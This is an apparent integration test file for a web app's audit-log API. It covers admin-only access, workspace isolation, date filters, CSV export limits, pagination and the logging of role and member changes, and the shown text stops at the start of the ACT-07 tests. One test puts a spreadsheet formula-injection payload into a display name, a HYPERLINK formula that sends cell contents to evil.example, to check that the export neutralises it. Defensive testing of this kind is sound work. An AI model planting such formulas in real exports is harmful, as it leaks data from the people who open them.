// tests/integration/routes/activities.audit-log.test.js
//
// Regression tests for the Activities audit-log findings (ACT-01 … ACT-10), run through
// the real Express app against real Postgres + PostgREST + Redis. Only Firebase/Resend
// and Supabase Auth's getUser() are stubbed (same as every other integration suite).
//
// Test names carry the finding ID. Each one asserts the CORRECT behaviour, so each would
// have failed before the remediation.

const crypto  = require('crypto');
const request = require('supertest');
const { getTestApp } = require('../../helpers/testApp');
const { supabaseAdmin } = require('../../../src/config/supabase');
const { mockAuthenticatedRequest } = require('../../helpers/authHelper');
const {
  seedWorkspaceWithAdmin, seedAdditionalMember, seedContainerWithParticipants, cleanupWorkspace,
} = require('../../helpers/dbHelper');
const { buildContainer, buildLedgerEntry } = require('../../fixtures/factories');
const { AUDIT_ACTIONS } = require('../../../src/constants/audit-actions');

// Minimal RFC 4180 reader: quoted cells, doubled quotes, newlines inside quotes.
function parseCsv(text) {
  const rows = []; let row = []; let cell = ''; let quoted = false;
  for (let i = 0; i < text.length; i += 1) {
    const ch = text[i];
    if (quoted) {
      if (ch === '"' && text[i + 1] === '"') { cell += '"'; i += 1; }
      else if (ch === '"') quoted = false;
      else cell += ch;
    } else if (ch === '"') quoted = true;
    else if (ch === ',') { row.push(cell); cell = ''; }
    else if (ch === '\n') { row.push(cell); rows.push(row); row = []; cell = ''; }
    else cell += ch;
  }
  if (cell !== '' || row.length) { row.push(cell); rows.push(row); }
  return rows;
}

describe('Activities audit log — remediation regression suite', () => {
  const app = getTestApp();
  const seededWorkspaceIds = [];

  afterAll(async () => {
    for (const id of seededWorkspaceIds) await cleanupWorkspace(supabaseAdmin, id).catch(() => {});
  });

  async function seedTenant({ adminName = 'Adaeze Admin' } = {}) {
    const { workspace, user, member } = await seedWorkspaceWithAdmin(supabaseAdmin, { member: { display_name: adminName } });
    seededWorkspaceIds.push(workspace.id);
    const { authHeader } = mockAuthenticatedRequest({ supabaseAdmin, userId: user.id, email: user.email });
    return { workspace, adminUser: user, admin: member, adminAuth: authHeader };
  }

  async function seedPerson(workspaceId, { role = 'member', name } = {}) {
    const { user, member } = await seedAdditionalMember(supabaseAdmin, workspaceId, { member: { role, ...(name ? { display_name: name } : {}) } });
    const { authHeader } = mockAuthenticatedRequest({ supabaseAdmin, userId: user.id, email: user.email });
    return { user, member, auth: authHeader };
  }

  const base = (ws) => `/v1/workspaces/${ws}`;
  const getLog = (ws, auth, qs = '') => request(app).get(`${base(ws)}/audit-log${qs}`).set('Authorization', auth);
  const getExport = (ws, auth, qs = '') => request(app).get(`${base(ws)}/audit-log/export${qs}`).set('Authorization', auth).buffer(true).parse((res, cb) => {
    let data = ''; res.setEncoding('utf8'); res.on('data', (c) => { data += c; }); res.on('end', () => cb(null, data));
  });

  async function insertRows(workspaceId, rows) {
    for (let i = 0; i < rows.length; i += 500) {
      const { error } = await supabaseAdmin.from('audit_log').insert(rows.slice(i, i + 500).map((r) => ({ workspace_id: workspaceId, action: 'task.created', target_type: 'task', ...r })));
      if (error) throw new Error(`insertRows: ${error.message}`);
    }
  }

  const detailsOf = (entry) => Object.fromEntries(entry.details.map((d) => [d.label, d.value]));
  const entriesFor = async (ws, auth, action) => (await getLog(ws, auth, `?action=${action}&per_page=100`)).body.data.entries;

  // ───────────────────────────────────────────────────────────── controls
  describe('controls that must keep holding', () => {
    it('ACT-C1: non-admins get 403 on all four audit-log endpoints', async () => {
      const { workspace } = await seedTenant();
      const { auth } = await seedPerson(workspace.id);

      for (const path of ['/audit-log', '/audit-log/export', '/audit-log/actions', '/audit-log/actors']) {
        const res = await request(app).get(`${base(workspace.id)}${path}`).set('Authorization', auth);
        expect(res.status).toBe(403);
      }
    });

    it('ACT-C2: an admin of workspace A cannot read workspace B (404) and never sees B\'s rows in A', async () => {
      const a = await seedTenant();
      const b = await seedTenant();
      await insertRows(b.workspace.id, [{ metadata: { only_in: 'B' } }]);
      await insertRows(a.workspace.id, [{ metadata: { only_in: 'A' } }]);

      expect((await getLog(b.workspace.id, a.adminAuth)).status).toBe(404);
      expect((await getExport(b.workspace.id, a.adminAuth)).status).toBe(404);

      const csv = (await getExport(a.workspace.id, a.adminAuth)).body;
      expect(csv).toContain('only_in');
      expect(csv).not.toContain('"B"');
      const list = (await getLog(a.workspace.id, a.adminAuth)).body.data.entries;
      expect(list.flatMap((e) => e.details.map((d) => d.value))).not.toContain('B');
    });

    it('ACT-C3: filtering by an actor id from another workspace returns nothing, not that workspace\'s data', async () => {
      const a = await seedTenant();
      const b = await seedTenant();
      await insertRows(b.workspace.id, [{ actor_member_id: b.admin.id }]);

      const res = await getLog(a.workspace.id, a.adminAuth, `?actor_member_id=${b.admin.id}`);

      expect(res.status).toBe(200);
      expect(res.body.data.entries).toHaveLength(0);
    });

    it('ACT-C4: the list payload stays an allowlist (no ids, IP, user agent or raw metadata)', async () => {
      const { workspace, adminAuth, admin } = await seedTenant();
      await insertRows(workspace.id, [{ actor_member_id: admin.id, target_id: crypto.randomUUID(), ip_address: '203.0.113.9', user_agent: 'UA-secret', metadata: { name: 'x', some_id: crypto.randomUUID() } }]);

      const entry = (await getLog(workspace.id, adminAuth)).body.data.entries[0];

      expect(Object.keys(entry).sort()).toEqual(['action', 'actor_name', 'created_at', 'details', 'id', 'target_type']);
      expect(JSON.stringify(entry)).not.toMatch(/203\.0\.113\.9|UA-secret|some_id/);
    });
  });

  // ───────────────────────────────────────────────────────────── ACT-01
  describe('ACT-01: the "To" date includes the whole selected day', () => {
    const day = '2026-03-10';
    async function seedDay() {
      const t = await seedTenant();
      await insertRows(t.workspace.id, [
        { created_at: '2026-03-09T23:59:59.999999Z', metadata: { tag: 'before' } },
        { created_at: `${day}T00:00:00Z`,            metadata: { tag: 'midnight' } },
        { created_at: `${day}T12:00:00Z`,            metadata: { tag: 'noon' } },
        { created_at: `${day}T23:59:59.999999Z`,     metadata: { tag: 'last-microsecond' } },
        { created_at: '2026-03-11T00:00:00Z',        metadata: { tag: 'after' } },
      ]);
      return t;
    }
    const tags = (entries) => entries.map((e) => detailsOf(e).Tag).sort();

    it('list: from=to=<day> returns every entry of that day and none of the neighbours', async () => {
      const { workspace, adminAuth } = await seedDay();

      const res = await getLog(workspace.id, adminAuth, `?from=${day}&to=${day}`);

      expect(res.status).toBe(200);
      expect(tags(res.body.data.entries)).toEqual(['last-microsecond', 'midnight', 'noon']);
      expect(res.body.meta.pagination.total).toBe(3);
    });

    it('export uses the same range', async () => {
      const { workspace, adminAuth } = await seedDay();

      const csv = parseCsv((await getExport(workspace.id, adminAuth, `?from=${day}&to=${day}`)).body);

      expect(csv.length - 1).toBe(3);
      const body = csv.slice(1).map((r) => r[5]).join(' ');
      expect(body).toContain('noon');
      expect(body).not.toContain('"after"');
      expect(body).not.toContain('before');
    });

    it('a date-only "to" alone includes the whole day and everything earlier', async () => {
      const { workspace, adminAuth } = await seedDay();

      const res = await getLog(workspace.id, adminAuth, `?to=${day}`);

      expect(tags(res.body.data.entries)).toEqual(['before', 'last-microsecond', 'midnight', 'noon']);
    });

    it('an instant "to" is inclusive down to the microsecond (what the page sends for the admin\'s own day)', async () => {
      const { workspace, adminAuth } = await seedDay();

      const res = await getLog(workspace.id, adminAuth, `?from=${encodeURIComponent(`${day}T00:00:00.000Z`)}&to=${encodeURIComponent(`${day}T23:59:59.999999Z`)}`);

      expect(tags(res.body.data.entries)).toEqual(['last-microsecond', 'midnight', 'noon']);
    });

    it('an offset instant selects the admin\'s local day (UTC+13 day starts the previous UTC evening)', async () => {
      const { workspace, adminAuth } = await seedTenant();
      await insertRows(workspace.id, [
        { created_at: '2026-03-09T10:59:59Z', metadata: { tag: 'local-prev-day' } },
        { created_at: '2026-03-09T11:00:00Z', metadata: { tag: 'local-day-start' } },
        { created_at: '2026-03-10T10:59:59Z', metadata: { tag: 'local-day-end' } },
        { created_at: '2026-03-10T11:00:00Z', metadata: { tag: 'local-next-day' } },
      ]);

      const res = await getLog(workspace.id, adminAuth, `?from=${encodeURIComponent('2026-03-10T00:00:00+13:00')}&to=${encodeURIComponent('2026-03-10T23:59:59.999999+13:00')}`);

      expect(tags(res.body.data.entries)).toEqual(['local-day-end', 'local-day-start']);
    });
  });

  // ───────────────────────────────────────────────────────────── ACT-02
  describe('ACT-02: formulas in the CSV are neutralised', () => {
    it('a member who renames themselves to a formula cannot plant it in the export', async () => {
      const { workspace, adminAuth } = await seedTenant();
      const evil = await seedPerson(workspace.id);
      const formula = '=HYPERLINK("https://evil.example/?x="&A1,"Click")';

      const rename = await request(app).patch(`${base(workspace.id)}/members/${evil.member.id}`).set('Authorization', evil.auth).send({ display_name: formula });
      expect(rename.status).toBe(200); // the name itself is allowed; the export must cope
      await insertRows(workspace.id, [{ actor_member_id: evil.member.id, action: 'task.completed' }]);

      const res = await getExport(workspace.id, adminAuth);

      const row = parseCsv(res.body).find((r) => r[1] === 'task.completed');
      expect(row[2]).toBe(`'${formula}`);
      for (const cell of parseCsv(res.body).slice(1).flat()) expect(cell).not.toMatch(/^[=+\-@\t\r]/);
    });

    it.each(['+1+1', '-2+3', '@SUM(A1)', '\t=1', '\r=1'])('Actor starting with %j is prefixed', async (name) => {
      const { workspace, adminAuth } = await seedTenant({ adminName: name });
      const admin = (await supabaseAdmin.from('workspace_members').select('id').eq('workspace_id', workspace.id).single()).data;
      await insertRows(workspace.id, [{ actor_member_id: admin.id }]);

      const row = parseCsv((await getExport(workspace.id, adminAuth)).body)[1];

      expect(row[2]).toBe(`'${name}`);
    });
  });

  // ───────────────────────────────────────────────────────────── ACT-03
  describe('ACT-03: export errors are reported and limit is validated', () => {
    it.each([
      ['actor_member_id=not-a-uuid'], ['from=garbage'], ['to=2026-02-30'],
      ['limit=0'], ['limit=-5'], ['limit=abc'], ['limit=50001'], ['limit=1.5'],
    ])('export ?%s -> 400 (no empty CSV with a 200)', async (qs) => {
      const { workspace, adminAuth } = await seedTenant();
      await insertRows(workspace.id, [{}]);

      const res = await request(app).get(`${base(workspace.id)}/audit-log/export?${qs}`).set('Authorization', adminAuth);

      expect(res.status).toBe(400);
      expect(res.body.error.code).toBe('VALIDATION_FAILED');
      expect(res.headers['content-type']).toMatch(/json/);
    });

    it('limit=abc no longer bypasses the cap and returns every row', async () => {
      const { workspace, adminAuth } = await seedTenant();
      await insertRows(workspace.id, Array.from({ length: 5 }, (_, i) => ({ metadata: { i } })));

      const res = await request(app).get(`${base(workspace.id)}/audit-log/export?limit=abc`).set('Authorization', adminAuth);

      expect(res.status).toBe(400);
    });

    it('the list endpoint rejects the same bad filters with 400 as well', async () => {
      const { workspace, adminAuth } = await seedTenant();
      for (const qs of ['actor_member_id=not-a-uuid', 'from=garbage']) {
        expect((await getLog(workspace.id, adminAuth, `?${qs}`)).status).toBe(400);
      }
    });

    it('a valid limit is honoured', async () => {
      const { workspace, adminAuth } = await seedTenant();
      await insertRows(workspace.id, Array.from({ length: 8 }, (_, i) => ({ metadata: { i } })));

      const res = await getExport(workspace.id, adminAuth, '?limit=3');

      expect(parseCsv(res.body).length - 1).toBe(3);
      expect(res.headers['x-total-count']).toBe('8');
      expect(res.headers['x-exported-count']).toBe('3');
      expect(res.headers['x-truncated']).toBe('true');
    });

    it('an empty log exports a header row with X-Truncated: false', async () => {
      const { workspace, adminAuth } = await seedTenant();

      const res = await getExport(workspace.id, adminAuth, '?action=nothing.matches');

      expect(res.status).toBe(200);
      expect(res.body).toBe('Date,Action,Actor,Target Type,Target ID,Metadata');
      expect(res.headers['x-total-count']).toBe('0');
      expect(res.headers['x-truncated']).toBe('false');
    });

    it('exposes the truncation headers to browsers (CORS)', async () => {
      const { workspace, adminAuth } = await seedTenant();

      const res = await request(app).get(`${base(workspace.id)}/audit-log/export`).set('Authorization', adminAuth).set('Origin', process.env.FRONTEND_URL);

      expect(res.headers['access-control-expose-headers']).toMatch(/X-Truncated/i);
      expect(res.headers['access-control-expose-headers']).toMatch(/X-Total-Count/i);
    });
  });

  // ───────────────────────────────────────────────────────────── ACT-04
  describe('ACT-04: the export delivers every entry (oldest included) or says it did not', () => {
    it('1,050 entries -> all 1,050 rows, newest first, no repeats, X-Truncated: false', async () => {
      const { workspace, adminAuth } = await seedTenant();
      const start = Date.parse('2026-01-01T00:00:00Z');
      await insertRows(workspace.id, Array.from({ length: 1050 }, (_, i) => ({ created_at: new Date(start + i * 1000).toISOString(), metadata: { n: i + 1 } })));

      const res = await getExport(workspace.id, adminAuth);

      const rows = parseCsv(res.body).slice(1);
      expect(rows).toHaveLength(1050);
      expect(JSON.parse(rows[0][5]).n).toBe(1050);          // newest first
      expect(JSON.parse(rows[1049][5]).n).toBe(1);          // the oldest entry made it
      expect(new Set(rows.map((r) => r[5])).size).toBe(1050);
      expect(res.headers['x-total-count']).toBe('1050');
      expect(res.headers['x-exported-count']).toBe('1050');
      expect(res.headers['x-truncated']).toBe('false');
    }, 60000);

    it('rows sharing one timestamp across the batch boundary are neither repeated nor skipped', async () => {
      const { workspace, adminAuth } = await seedTenant();
      const tie = '2026-02-01T10:00:00.123456Z';
      await insertRows(workspace.id, [
        ...Array.from({ length: 495 }, (_, i) => ({ created_at: new Date(Date.parse('2026-03-01T00:00:00Z') + i * 1000).toISOString(), metadata: { g: 'newer', i } })),
        ...Array.from({ length: 30 }, (_, i) => ({ created_at: tie, metadata: { g: 'tie', i } })),
        ...Array.from({ length: 1000 }, (_, i) => ({ created_at: new Date(Date.parse('2026-01-01T00:00:00Z') + i * 1000).toISOString(), metadata: { g: 'older', i } })),
      ]);
      // 480 newest + 495 newer = 975 rows ahead of the tie, so the 30 tied rows occupy
      // positions 976-1005 and the first 1000-row batch ends in the middle of them.
      await insertRows(workspace.id, Array.from({ length: 480 }, (_, i) => ({ created_at: new Date(Date.parse('2026-04-01T00:00:00Z') + i * 1000).toISOString(), metadata: { g: 'newest', i } })));

      const res = await getExport(workspace.id, adminAuth);

      const rows = parseCsv(res.body).slice(1).map((r) => JSON.parse(r[5]));
      expect(rows).toHaveLength(480 + 495 + 30 + 1000);
      const key = (m) => `${m.g}:${m.i}`;
      expect(new Set(rows.map(key)).size).toBe(rows.length);
      expect(rows.filter((m) => m.g === 'tie')).toHaveLength(30);
    }, 60000);

    it('limit=1000 with 1,050 entries returns 1,000 and says so (total 1050, truncated)', async () => {
      const { workspace, adminAuth } = await seedTenant();
      await insertRows(workspace.id, Array.from({ length: 1050 }, (_, i) => ({ metadata: { n: i } })));

      const res = await getExport(workspace.id, adminAuth, '?limit=1000');

      expect(parseCsv(res.body).length - 1).toBe(1000);
      expect(res.headers['x-total-count']).toBe('1050');
      expect(res.headers['x-exported-count']).toBe('1000');
      expect(res.headers['x-truncated']).toBe('true');
    }, 60000);

    it('entries written while the export runs cannot cause a repeated row', async () => {
      const { workspace, adminAuth, admin } = await seedTenant();
      await insertRows(workspace.id, Array.from({ length: 2500 }, (_, i) => ({ created_at: new Date(Date.parse('2026-01-01T00:00:00Z') + i * 1000).toISOString(), metadata: { n: i } })));

      const exporting = getExport(workspace.id, adminAuth);
      const writers = Promise.all(Array.from({ length: 6 }, (_, k) => insertRows(workspace.id, Array.from({ length: 25 }, (_, i) => ({ actor_member_id: admin.id, metadata: { live: `${k}-${i}` } })))));
      const [res] = await Promise.all([exporting, writers]);

      const rows = parseCsv(res.body).slice(1);
      expect(new Set(rows.map((r) => r[5])).size).toBe(rows.length);                 // no duplicates
      const original = rows.filter((r) => JSON.parse(r[5]).n !== undefined);
      expect(original).toHaveLength(2500);                                            // nothing pre-existing was lost
    }, 90000);
  });

  // ───────────────────────────────────────────────────────────── ACT-08 / SE-2
  describe('ACT-08: pages past the end', () => {
    it('20 entries: page 2 and page 3 and page 99 are 200 with an empty list and the real total', async () => {
      const { workspace, adminAuth } = await seedTenant();
      await insertRows(workspace.id, Array.from({ length: 20 }, (_, i) => ({ metadata: { i } })));

      for (const page of [2, 3, 99]) {
        const res = await getLog(workspace.id, adminAuth, `?page=${page}&per_page=20`);
        expect(res.status).toBe(200);
        expect(res.body.data.entries).toEqual([]);
        expect(res.body.meta.pagination).toMatchObject({ page, per_page: 20, total: 20, total_pages: 1 });
      }
    });

    it('an empty workspace and a filter with no matches both stay 200', async () => {
      const { workspace, adminAuth } = await seedTenant();

      expect((await getLog(workspace.id, adminAuth, '?page=5')).status).toBe(200);
      const res = await getLog(workspace.id, adminAuth, '?page=5&action=nope.nothing');
      expect(res.status).toBe(200);
      expect(res.body.meta.pagination.total).toBe(0);
    });

    it('a past-the-end page keeps the filter\'s total, not the workspace total', async () => {
      const { workspace, adminAuth } = await seedTenant();
      await insertRows(workspace.id, [...Array.from({ length: 7 }, () => ({ action: 'ledger.confirmed' })), ...Array.from({ length: 30 }, () => ({}))]);

      const res = await getLog(workspace.id, adminAuth, '?action=ledger.confirmed&page=3&per_page=5');

      expect(res.status).toBe(200);
      expect(res.body.meta.pagination).toMatchObject({ total: 7, total_pages: 2 });
    });
  });

  describe('SE-2: pages are stable when many rows share one timestamp', () => {
    it('45 rows with an identical created_at are each returned exactly once across 3 pages', async () => {
      const { workspace, adminAuth } = await seedTenant();
      await insertRows(workspace.id, Array.from({ length: 45 }, (_, i) => ({ created_at: '2026-03-10T12:00:00Z', metadata: { i } })));

      const seen = [];
      for (const page of [1, 2, 3]) {
        const res = await getLog(workspace.id, adminAuth, `?page=${page}&per_page=20`);
        seen.push(...res.body.data.entries.map((e) => e.id));
      }

      expect(seen).toHaveLength(45);
      expect(new Set(seen).size).toBe(45);
    });
  });

  // ───────────────────────────────────────────────────────────── ACT-09 / ACT-10
  describe('ACT-09: the Action filter source covers every action', () => {
    it('GET /audit-log/actions returns all actions the backend can write, with labels', async () => {
      const { workspace, adminAuth } = await seedTenant();

      const res = await request(app).get(`${base(workspace.id)}/audit-log/actions`).set('Authorization', adminAuth);

      expect(res.status).toBe(200);
      expect(res.body.data.actions.map((a) => a.value).sort()).toEqual(Object.values(AUDIT_ACTIONS).sort());
      expect(res.body.data.actions.every((a) => a.label)).toBe(true);
      expect(res.body.data.actions.map((a) => a.value)).toEqual(expect.arrayContaining(['member.invited', 'group.deleted', 'member.role_changed']));
    });
  });

  describe('ACT-10: removed members can be chosen as an actor', () => {
    it('lists removed members (flagged) and only this workspace\'s people; filtering by one returns their history', async () => {
      const { workspace, adminAuth, admin } = await seedTenant();
      const gone = await seedPerson(workspace.id, { name: 'Chidi Removed' });
      const stays = await seedPerson(workspace.id, { name: 'Ngozi Plain' });
      const other = await seedTenant({ adminName: 'Other Workspace Person' });
      await insertRows(workspace.id, [{ actor_member_id: gone.member.id, action: 'task.completed' }]);
      expect((await request(app).delete(`${base(workspace.id)}/members/${gone.member.id}`).set('Authorization', adminAuth)).status).toBe(200);

      const res = await request(app).get(`${base(workspace.id)}/audit-log/actors`).set('Authorization', adminAuth);

      expect(res.status).toBe(200);
      const byId = Object.fromEntries(res.body.data.actors.map((a) => [a.id, a]));
      expect(byId[gone.member.id]).toEqual({ id: gone.member.id, display_name: 'Chidi Removed', removed: true });
      expect(byId[stays.member.id]).toMatchObject({ removed: false });
      expect(byId[admin.id]).toMatchObject({ removed: false });
      expect(byId[other.admin.id]).toBeUndefined();
      const names = res.body.data.actors.map((a) => a.display_name);
      expect(names).toEqual([...names].sort((a, b) => a.localeCompare(b)));

      const filtered = await getLog(workspace.id, adminAuth, `?actor_member_id=${gone.member.id}&action=task.completed`);
      expect(filtered.body.data.entries).toHaveLength(1);
      expect(filtered.body.data.entries[0].actor_name).toBe('Chidi Removed');
    });
  });

  // ───────────────────────────────────────────────────────────── ACT-05
  describe('ACT-05: role and access changes appear on Activities', () => {
    it('promoting a member to admin adds a member.role_changed entry naming the person and both roles', async () => {
      const { workspace, adminAuth } = await seedTenant({ adminName: 'Adaeze Admin' });
      const pat = await seedPerson(workspace.id, { name: 'Promotee Pat' });
      const before = (await getLog(workspace.id, adminAuth)).body.meta.pagination.total;

      const res = await request(app).patch(`${base(workspace.id)}/members/${pat.member.id}`).set('Authorization', adminAuth).send({ role: 'admin' });
      expect(res.status).toBe(200);

      const after = await getLog(workspace.id, adminAuth);
      expect(after.body.meta.pagination.total).toBe(before + 1);
      const [entry] = await entriesFor(workspace.id, adminAuth, 'member.role_changed');
      expect(entry.actor_name).toBe('Adaeze Admin');
      expect(entry.target_type).toBe('workspace_member');
      expect(detailsOf(entry)).toEqual({ Member: 'Promotee Pat', 'Previous role': 'member', 'New role': 'admin' });
      expect(entry.details.map((d) => d.label)).toEqual(['Member', 'Previous role', 'New role']); // order survives jsonb
    });

    it('the profile history (member_profile_audit) still gets its row — nothing was moved, only added', async () => {
      const { workspace, adminAuth } = await seedTenant();
      const pat = await seedPerson(workspace.id);

      await request(app).patch(`${base(workspace.id)}/members/${pat.member.id}`).set('Authorization', adminAuth).send({ role: 'admin' });

      const { data } = await supabaseAdmin.from('member_profile_audit').select('field_name, old_value, new_value').eq('workspace_member_id', pat.member.id);
      expect(data).toEqual([{ field_name: 'role', old_value: 'member', new_value: 'admin' }]);
    });

    it('demoting an admin is logged too', async () => {
      const { workspace, adminAuth } = await seedTenant();
      const second = await seedPerson(workspace.id, { role: 'admin', name: 'Second Admin' });

      await request(app).patch(`${base(workspace.id)}/members/${second.member.id}`).set('Authorization', adminAuth).send({ role: 'member' });

      const [entry] = await entriesFor(workspace.id, adminAuth, 'member.role_changed');
      expect(detailsOf(entry)).toMatchObject({ Member: 'Second Admin', 'Previous role': 'admin', 'New role': 'member' });
    });

    it('deactivating and reactivating a member are logged', async () => {
      const { workspace, adminAuth } = await seedTenant();
      const pat = await seedPerson(workspace.id, { name: 'Sleepy Sam' });

      await request(app).patch(`${base(workspace.id)}/members/${pat.member.id}`).set('Authorization', adminAuth).send({ is_active: false });
      await request(app).patch(`${base(workspace.id)}/members/${pat.member.id}`).set('Authorization', adminAuth).send({ is_active: true });

      expect(detailsOf((await entriesFor(workspace.id, adminAuth, 'member.deactivated'))[0])).toEqual({ Member: 'Sleepy Sam' });
      expect(detailsOf((await entriesFor(workspace.id, adminAuth, 'member.reactivated'))[0])).toEqual({ Member: 'Sleepy Sam' });
    });

    it('an unchanged role, a name edit, and a rejected change write nothing', async () => {
      const { workspace, adminAuth } = await seedTenant();
      const pat = await seedPerson(workspace.id);
      const total = async () => (await getLog(workspace.id, adminAuth)).body.meta.pagination.total;
      const before = await total();

      await request(app).patch(`${base(workspace.id)}/members/${pat.member.id}`).set('Authorization', adminAuth).send({ role: 'member' });
      await request(app).patch(`${base(workspace.id)}/members/${pat.member.id}`).set('Authorization', adminAuth).send({ display_name: 'Renamed Pat' });
      const forbidden = await request(app).patch(`${base(workspace.id)}/members/${pat.member.id}`).set('Authorization', pat.auth).send({ role: 'admin' });

      expect(forbidden.status).toBe(403);
      expect(await total()).toBe(before);
    });

    it('the last-admin guard still refuses, and writes nothing', async () => {
      const { workspace, adminAuth, admin } = await seedTenant();
      const before = (await getLog(workspace.id, adminAuth)).body.meta.pagination.total;

      const res = await request(app).patch(`${base(workspace.id)}/members/${admin.id}`).set('Authorization', adminAuth).send({ role: 'member' });

      expect(res.status).toBe(422);
      expect((await getLog(workspace.id, adminAuth)).body.meta.pagination.total).toBe(before);
    });

    it('the new actions are admin-only on the dashboard feed', async () => {
      const { workspace, adminAuth } = await seedTenant();
      const pat = await seedPerson(workspace.id);
      await request(app).patch(`${base(workspace.id)}/members/${pat.member.id}`).set('Authorization', adminAuth).send({ role: 'admin' });
      const watcher = await seedPerson(workspace.id);

      const res = await request(app).get(`${base(workspace.id)}/dashboard`).set('Authorization', watcher.auth);

      expect(res.status).toBe(200);
      expect(JSON.stringify(res.body)).not.toMatch(/role_changed|changed a member's role/);
    });
  });

  // ───────────────────────────────────────────────────────────── ACT-06
  describe('ACT-06: entries say what they were about (and keep saying it after a rename or delete)', () => {
    it('member removed -> the entry names who', async () => {
      const { workspace, adminAuth } = await seedTenant({ adminName: 'Adaeze Admin' });
      const chidi = await seedPerson(workspace.id, { name: 'Chidi Removed' });

      await request(app).delete(`${base(workspace.id)}/members/${chidi.member.id}`).set('Authorization', adminAuth);

      const [entry] = await entriesFor(workspace.id, adminAuth, 'member.removed');
      expect(entry.actor_name).toBe('Adaeze Admin');
      expect(detailsOf(entry)).toEqual({ Member: 'Chidi Removed' });
    });

    it('container deleted / archived / restored -> the entry names the container, even though it is deleted', async () => {
      const { workspace, adminAuth, admin } = await seedTenant();
      const { container } = await seedContainerWithParticipants(supabaseAdmin, { workspaceId: workspace.id, createdBy: admin.id, containerOverrides: { name: 'Aunt Ada 60th Fund' } });

      expect((await request(app).post(`${base(workspace.id)}/containers/${container.id}/archive`).set('Authorization', adminAuth)).status).toBe(200);
      expect((await request(app).delete(`${base(workspace.id)}/containers/${container.id}`).set('Authorization', adminAuth)).status).toBe(200);
      expect((await request(app).post(`${base(workspace.id)}/containers/${container.id}/restore`).set('Authorization', adminAuth)).status).toBe(200);

      for (const action of ['container.archived', 'container.deleted', 'container.restored']) {
        expect(detailsOf((await entriesFor(workspace.id, adminAuth, action))[0])).toEqual({ Container: 'Aunt Ada 60th Fund' });
      }
    });

    it('the snapshot survives a later rename of the container', async () => {
      const { workspace, adminAuth, admin } = await seedTenant();
      const { container } = await seedContainerWithParticipants(supabaseAdmin, { workspaceId: workspace.id, createdBy: admin.id, containerOverrides: { name: 'Old Name' } });
      await request(app).post(`${base(workspace.id)}/containers/${container.id}/archive`).set('Authorization', adminAuth);

      await supabaseAdmin.from('containers').update({ name: 'New Name' }).eq('id', container.id);

      expect(detailsOf((await entriesFor(workspace.id, adminAuth, 'container.archived'))[0]).Container).toBe('Old Name');
    });

    it('container settings changed -> names the container and what changed', async () => {
      const { workspace, adminAuth, admin } = await seedTenant();
      const { container } = await seedContainerWithParticipants(supabaseAdmin, { workspaceId: workspace.id, createdBy: admin.id, containerOverrides: { name: 'Reunion Fund' } });

      const res = await request(app).patch(`${base(workspace.id)}/containers/${container.id}`).set('Authorization', adminAuth).send({ description: 'Updated' });
      expect(res.status).toBe(200);

      const [entry] = await entriesFor(workspace.id, adminAuth, 'container.settings_changed');
      expect(detailsOf(entry)).toMatchObject({ Container: 'Reunion Fund' });
      expect(detailsOf(entry).Changed).toContain('description');
    });

    it('groups: created / member removed / deleted all name the group (and the member)', async () => {
      const { workspace, adminAuth } = await seedTenant();
      const ngozi = await seedPerson(workspace.id, { name: 'Ngozi Plain' });
      const created = await request(app).post(`${base(workspace.id)}/groups`).set('Authorization', adminAuth).send({ name: 'The Elders', member_ids: [ngozi.member.id] });
      const groupId = created.body.data.group.id;

      await request(app).delete(`${base(workspace.id)}/groups/${groupId}/members/${ngozi.member.id}`).set('Authorization', adminAuth);
      await request(app).delete(`${base(workspace.id)}/groups/${groupId}`).set('Authorization', adminAuth);

      expect(detailsOf((await entriesFor(workspace.id, adminAuth, 'group.member_removed'))[0])).toEqual({ Group: 'The Elders', Member: 'Ngozi Plain' });
      expect(detailsOf((await entriesFor(workspace.id, adminAuth, 'group.deleted'))[0])).toEqual({ Name: 'The Elders' });
    });

    it('ledger: submitted, confirmed and rejected entries name the pool, the member and the amount', async () => {
      const { workspace, adminAuth, admin } = await seedTenant();
      const ngozi = await seedPerson(workspace.id, { name: 'Ngozi Plain' });
      const { container } = await seedContainerWithParticipants(supabaseAdmin, {
        workspaceId: workspace.id, createdBy: admin.id,
        containerOverrides: { name: 'Roof Fund', enable_money: true },
        participants: [{ workspace_member_id: ngozi.member.id, money_enabled: true }],
      });
      const ledger = `${base(workspace.id)}/containers/${container.id}/ledger`;
      const body = { entry_type: 'contribution', original_amount: 50, original_currency: 'USD', base_amount: 50 };

      const a = await request(app).post(ledger).set('Authorization', ngozi.auth).set('X-Idempotency-Key', crypto.randomUUID()).send(body);
      const b = await request(app).post(ledger).set('Authorization', ngozi.auth).set('X-Idempotency-Key', crypto.randomUUID()).send(body);
      expect([a.status, b.status]).toEqual([201, 201]);
      expect((await request(app).post(`${ledger}/${a.body.data.entry.id}/confirm`).set('Authorization', adminAuth)).status).toBe(200);
      expect((await request(app).post(`${ledger}/${b.body.data.entry.id}/reject`).set('Authorization', adminAuth).send({ reason: 'No transfer' })).status).toBe(200);

      const expected = { Container: 'Roof Fund', Contributor: 'Ngozi Plain', Amount: '50 USD' };
      expect(detailsOf((await entriesFor(workspace.id, adminAuth, 'ledger.submitted'))[0])).toMatchObject(expected);
      expect(detailsOf((await entriesFor(workspace.id, adminAuth, 'ledger.confirmed'))[0])).toMatchObject(expected);
      expect(detailsOf((await entriesFor(workspace.id, adminAuth, 'ledger.rejected'))[0])).toMatchObject({ ...expected, Reason: 'No transfer' });
    });

    it('details never expose raw ids', async () => {
      const { workspace, adminAuth, admin } = await seedTenant();
      const { container } = await seedContainerWithParticipants(supabaseAdmin, { workspaceId: workspace.id, createdBy: admin.id });
      await request(app).post(`${base(workspace.id)}/containers/${container.id}/archive`).set('Authorization', adminAuth);

      const all = (await getLog(workspace.id, adminAuth, '?per_page=100')).body.data.entries;

      expect(all.length).toBeGreaterThan(0);
      expect(JSON.stringify(all.map((e) => e.details))).not.toMatch(/[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}/i);
    });

    it('the CSV carries the same snapshot in its Metadata column', async () => {
      const { workspace, adminAuth } = await seedTenant();
      const chidi = await seedPerson(workspace.id, { name: 'Chidi Removed' });
      await request(app).delete(`${base(workspace.id)}/members/${chidi.member.id}`).set('Authorization', adminAuth);

      const row = parseCsv((await getExport(workspace.id, adminAuth)).body).find((r) => r[1] === 'member.removed');

      expect(JSON.parse(row[5])).toEqual({ member_name: 'Chidi Removed' });
    });
  });

  // ───────────────────────────────────────────────────────────── ACT-07
  describe('ACT-07: a removal is only recorded if it happened', () => {
